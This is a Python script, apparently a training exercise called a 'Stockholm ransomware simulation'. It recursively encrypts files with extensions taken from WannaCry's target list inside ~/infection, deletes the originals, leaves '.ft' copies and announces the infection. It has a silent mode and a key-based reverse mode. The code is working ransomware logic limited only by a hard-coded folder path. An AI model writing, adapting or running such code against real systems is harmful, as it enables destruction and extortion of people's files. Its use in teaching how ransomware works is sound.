import argparse
from cryptography.fernet import Fernet
from pathlib import Path
from base64 import b64encode
import hashlib

WANNACRY_EXTENSIONS = {
    '.doc', '.docx', '.xls', '.xlsx', '.ppt', '.pptx',
    '.pdf', '.jpg', '.jpeg', '.png', '.bmp', '.gif',
    '.zip', '.rar', '.tar', '.gz', '.7z',
    '.mp3', '.mp4', '.avi', '.mkv',
    '.db', '.sql', '.mdb', '.accdb',
    '.java', '.py', '.cpp', '.c', '.js', '.html', '.css'
}

def validate_key(args):
    if args.key is None or len(args.key) < 16:
        raise ValueError("key must be available and bigger than 16 characters")
    key_bytes = args.key.encode()
    key_32byte = hashlib.sha256(key_bytes).digest()
    key_base64 = b64encode(key_32byte)

    return key_base64

def encrypt(fernet, args):
    infection = Path.home() / "infection"
    if not infection.exists():
        if not args.silent:
            print("Infection directory not found")
        return
    for path in infection.rglob("*"):
        if path.is_file() and path.suffix in WANNACRY_EXTENSIONS:
            try:
                with open(path, 'rb') as f:
                    file_content = f.read()
                encrypted_content = fernet.encrypt(file_content)
                new_path = path.with_suffix(path.suffix + '.ft')
                with open(new_path, 'wb') as f:
                    f.write(encrypted_content)
                path.unlink()
                if not args.silent:
                    print(f"Encrypted: {path.name}")
            except:
                if not args.silent:
                    print(f"Error encrypting {path}")
    if not args.silent:
        print("I've infected your directory :)")

def reverse(fernet, args):
    infection = Path.home() / "infection"
    if not infection.exists():
        if not args.silent:
            print("Infection directory not found")
        return
    for path in infection.rglob("*.ft"):
        if path.is_file():
            try:
                with open(path, 'rb') as f:
                    encrypted_content = f.read()
                decrypted_content = fernet.decrypt(encrypted_content)
                original_path = path.with_suffix('')
                with open(original_path, 'wb') as f:
                    f.write(decrypted_content)
                path.unlink()
                if not args.silent:
                    print(f"Decrypted: {original_path.name}")
            except:
                if not args.silent:
                    print(f"Error decrypting {path}")
    if not args.silent:
        print("I've de-infected your directory :)")

def main():
    parser = argparse.ArgumentParser(description='Stockholm ransomware simulation')
    parser.add_argument(
        '-v', '--version',
        action='version',
        version='%(prog)s 1.0.0',
        help='Show program version and exit'
    )
    parser.add_argument(
        '-r', '--reverse',
        action='store_true',
        help='reverse the infection and frees the file'
    )
    parser.add_argument(
        '-s', '--silent',
        action='store_true',
        help='silent mode does not produce any output'
    )
    parser.add_argument(
        'key',
        type=str,
        nargs='?',
        help='the key that will be used for the infecting and defecting the directory'
    )
    args = parser.parse_args()
    try:
        key = validate_key(args)
        fernet = Fernet(key)
        if args.reverse:
            reverse(fernet, args)

        else:
            encrypt(fernet, args)
    except:
        if not args.silent:
            print("Error")

if __name__ == "__main__":
    main()